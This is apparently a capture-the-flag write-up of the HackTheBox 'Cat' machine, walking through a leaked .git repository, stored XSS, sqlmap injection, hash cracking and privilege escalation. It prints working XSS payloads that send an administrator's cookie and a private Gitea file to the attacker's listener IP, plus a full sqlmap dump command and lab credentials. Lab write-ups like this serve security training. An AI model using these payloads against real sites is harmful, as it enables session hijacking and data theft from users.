---
title: "Cat HackTheBox Writeup: Git Source Leaks and Stored XSS"
description: >-
  Cat HackTheBox Medium Linux machine writeup covering Directory Fuzzing (.git
  file), Source Code Analysis (Git Repository Dump), Stored XSS Exploitation &
  Session Hijacking, SQL Injection (SQLite) usin
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - cat
  - directory-fuzzing-git-file
  - source-code-analysis-git-repository-dump
  - stored-xss-exploitation-and-session-hijacking
  - sql-injection-sqlite-using-sqlmap
  - password-hash-cracking
  - port-forwarding-via-ssh
  - exploitation-of-gitea-v1-22-0-stored-xss
  - sensitive-data-exfiltration-via-xss-payloads
  - penetration-testing
  - privilege-escalation
---

# Cat

{% embed url="https://app.hackthebox.com/machines/646" %}

{% hint style="warning" %}
**Skills:**

* Directory Fuzzing (.git file)
* Source Code Analysis (Git Repository Dump)
* Stored XSS Exploitation & Session Hijacking
* SQL Injection (SQLite) using sqlmap
* Password Hash Cracking
* Port Forwarding via SSH
* Exploitation of Gitea (v1.22.0) – Stored XSS
* Sensitive Data Exfiltration via XSS Payloads
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{36A13240-08CF-49ED-8E15-5EDA5B72AE08}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{F8B5AC81-EDA3-4223-8B19-D22753B5B0A9}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.53 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{1057D700-0721-42D3-9735-B60ABF544C4A}.png" alt=""><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```purebasic
nmap -sCV -p22,80 10.10.11.53 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2931).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/{33B51646-9756-4102-AC27-56EC6F5E6CEF}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/{43D645F4-4C24-4B58-A750-9EF530266ACF}.png" alt=""><figcaption></figcaption></figure>

By accessing the `http://cat.htb` site, you will find a registration form.

<figure><img src="../../../.gitbook/assets/{DD4FF287-BBB5-4592-AB8D-592D7CB00AC1}.png" alt=""><figcaption></figcaption></figure>

We also notice a voting functionality.

<figure><img src="../../../.gitbook/assets/{9EF9FF4C-F1A5-4E3B-B50C-800F1A2A40B4}.png" alt=""><figcaption></figcaption></figure>

**Directory fuzzing**

We run `gobuster` to discover hidden paths:

```bash
gobuster dir -u http://cat.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -x php
```

<figure><img src="../../../.gitbook/assets/{2D9B08C2-9EF3-4DA2-829D-FB1152F9DA81}.png" alt=""><figcaption></figcaption></figure>

This reveals several interesting files, including a `.git` directory.

<figure><img src="../../../.gitbook/assets/{333D743D-4D23-4D7C-9767-21B721325D82}.png" alt="" width="563"><figcaption></figcaption></figure>

**Git repository dump**

We use `git-dumper` to retrieve the contents of the repository:

```bash
git-dumper http://cat.htb/.git git
```

<figure><img src="../../../.gitbook/assets/image (2932).png" alt=""><figcaption></figcaption></figure>

By inspecting the source code, we identify an **SQL vulnerability** as well as a possibility of **stored XSS**.

<figure><img src="../../../.gitbook/assets/image (2933).png" alt=""><figcaption></figcaption></figure>

## Vulnerability XSS

The application accepts _username_ and _email_ fields without proper filtering. This allows the injection of malicious scripts.

<figure><img src="../../../.gitbook/assets/{7E675F74-A87C-400F-8F48-032113ADFC7A}.png" alt=""><figcaption></figcaption></figure>

**Payload XSS**

We create a user with the following name:

```javascript
<script>document.location='http://10.10.14.154:8081/?c='+document.cookie;</script>
```

**Receiving the admin cookie**

We listen on port 8081:

```bash
python -m http.server 8081
```

<figure><img src="../../../.gitbook/assets/{D2B4E367-F711-49BC-8357-6FCD46C36B45}.png" alt=""><figcaption></figcaption></figure>

Once the cookie is captured, we obtain the administrator session:

<figure><img src="../../../.gitbook/assets/image (2934).png" alt=""><figcaption></figcaption></figure>

We modify our session cookie for that of the admin and access the **administration console**.

<figure><img src="../../../.gitbook/assets/image (2935).png" alt=""><figcaption></figcaption></figure>

## Injection SQL (SQLite)

<figure><img src="../../../.gitbook/assets/image (2936).png" alt=""><figcaption></figcaption></figure>

With admin access, launch `sqlmap` on a vulnerable form

{% code overflow="wrap" %}
```bash
sqlmap -u "http://cat.htb/accept_cat.php" --cookie="PHPSESSID=i4cao7dtdfk1bs713p57cfq719" --data="catId=1&catName=123" -p catName --level 3 --risk 3 --batch --random-agent --tables --dump --dbms=sqlite --threads 10
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2937).png" alt=""><figcaption></figcaption></figure>

**Hash recovery**

We obtain the users' **password hashes**. Here are some examples:

```
d1bbba3670feb9435c9841e46e60ee2f
ac369922d560f17d6eeb8b2c7dec498c
42846631708f69c00ec0c0a8aa4a92ad
39e153e825c4a3d314a0dc7f7475ddbe
781593e060f8d065cd7281c5ec5b4b86
1b6dce240bbfbc0905a664ad199e18f8
c598f6b844a36fa7836fba0835f1f6
e41ccefa439fc454f7eadbf1f139ed8a
24a8ec003ac2e1b3c5953a6f95f8f565
88e4dceccd48820cf77b5cf6c08698ad
```

**Password cracking**

Using [CrackStation](https://crackstation.net/), we successfully identify the password for user `rosa`:

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/{2D327CE5-420B-4484-8241-3F9A555AB405}.png" alt=""><figcaption></figcaption></figure>

* **username** : rosa
* **password** : soyunaprincesarosa

SSH connection with the retrieved credentials:

```bash
ssh rosa@cat.htb
```

<figure><img src="../../../.gitbook/assets/{B73874B2-6A4E-4FF6-8D7F-E79235F43528}.png" alt=""><figcaption></figcaption></figure>

### Pivoting User Axel

#### Enumeration LinPEAS:

```bash
./linpeas.sh
```

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20250401-a1b119bc" %}

Rosa is in the `adm` group, access to:

```bash
cat /var/log/apache2/access.log | grep "axel"
```

<figure><img src="../../../.gitbook/assets/image (2938).png" alt=""><figcaption></figcaption></figure>

Credentials found:

* Username: axel
* Password : aNdZwgC4tI9gnVXv/\_e3Q

<figure><img src="../../../.gitbook/assets/image (2939).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2940).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege escalation

### Discovery of internal ports:

```bash
netstat -tuln
```

* **Node.js** (port 3000)
* **SMTP** (587, 25)

Services identified

<figure><img src="../../../.gitbook/assets/image (2945).png" alt=""><figcaption></figcaption></figure>

#### Port Forwarding

```bash
sudo ssh -L 3000:127.0.0.1:3000 -L 587:127.0.0.1:587 -L 25:127.0.0.1:25 axel@cat.htb
```

### XSS Vulnerability in Gitea v1.22.0

On `http://localhost:3000` -> **Gitea** is accessible.

<figure><img src="../../../.gitbook/assets/{1879616B-7399-4046-AD97-B5758EB0CB84}.png" alt=""><figcaption></figcaption></figure>

Log in with Axel's credentials.

<figure><img src="../../../.gitbook/assets/image (2942).png" alt=""><figcaption></figcaption></figure>

Vulnerability XSS connue.

<figure><img src="../../../.gitbook/assets/image (2944).png" alt=""><figcaption></figcaption></figure>

We create a project with a description containing:

```bash
<a href=javascript:alert()>XSS test</a>
```

<figure><img src="../../../.gitbook/assets/image (2947).png" alt=""><figcaption></figcaption></figure>

* Result:

<figure><img src="../../../.gitbook/assets/image (2946).png" alt=""><figcaption></figcaption></figure>

### Mail intercepted via LinPEAS

<figure><img src="../../../.gitbook/assets/image (2948).png" alt=""><figcaption></figcaption></figure>

Email content:

* jobert@localhost must check the Gitea repository

<figure><img src="../../../.gitbook/assets/image (2949).png" alt=""><figcaption></figcaption></figure>

We send an XSS link containing an exfiltration script which reads the content of the `index.php` page of the Gitea repository, encodes it in Base64, then sends it to our web server

{% code overflow="wrap" %}
```bash
<a href="javascript:fetch('http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php').then(response => response.text()).then(data => fetch('http://10.10.14.192:8080/?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));">PWNED</a>
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2952).png" alt=""><figcaption></figcaption></figure>

#### Via our web server

```bash
python -m http.server 8080
```

<figure><img src="../../../.gitbook/assets/image (2953).png" alt=""><figcaption></figcaption></figure>

#### Exfiltrated content (base64 decoded):

```bash
echo "PD9waHAKJHZhbGlkX3VzZXJuYW1lID0gJ2FkbWluJzsKJHZhbGlkX3Bhc3N3b3JkID0gJ0lLdzc1ZVIwTVI3Q01JeGhIMCc7CgppZiAoIWlzc2V0KCRfU0VSVkVSWydQSFBfQVVUSF9VU0VSJ10pIHx8ICFpc3NldCgkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSkgfHwgCiAgICAkX1NFUlZFUlsnUEhQX0FVVEhfVVNFUiddICE9ICR2YWxpZF91c2VybmFtZSB8fCAkX1NFUlZFUlsnUEhQX0FVVEhfUFcnXSAhPSAkdmFsaWRfcGFzc3dvcmQpIHsKICAgIAogICAgaGVhZGVyKCdXV1ctQXV0aGVudGljYXRlOiBCYXNpYyByZWFsbT0iRW1wbG95ZWUgTWFuYWdlbWVudCInKTsKICAgIGhlYWRlcignSFRUUC8xLjAgNDAxIFVuYXV0aG9yaXplZCcpOwogICAgZXhpdDsKfQoKaGVhZGVyKCdMb2NhdGlvbjogZGFzaGJvYXJkLnBocCcpOwpleGl0Owo%2FPgoK" | base64 -d 
```

* $valid/\_username = 'admin';
* $valid/\_password = 'IKw75eR0MR7CMIxhH0';

<figure><img src="../../../.gitbook/assets/image (2954).png" alt=""><figcaption></figcaption></figure>

#### Root Escalation

There is a reuse of credentials for the root user

```bash
su root
```

<figure><img src="../../../.gitbook/assets/image (2955).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2956).png" alt="" width="487"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E04D0081-7244-49A2-9047-BB42B52969A2}.png" alt=""><figcaption></figcaption></figure>
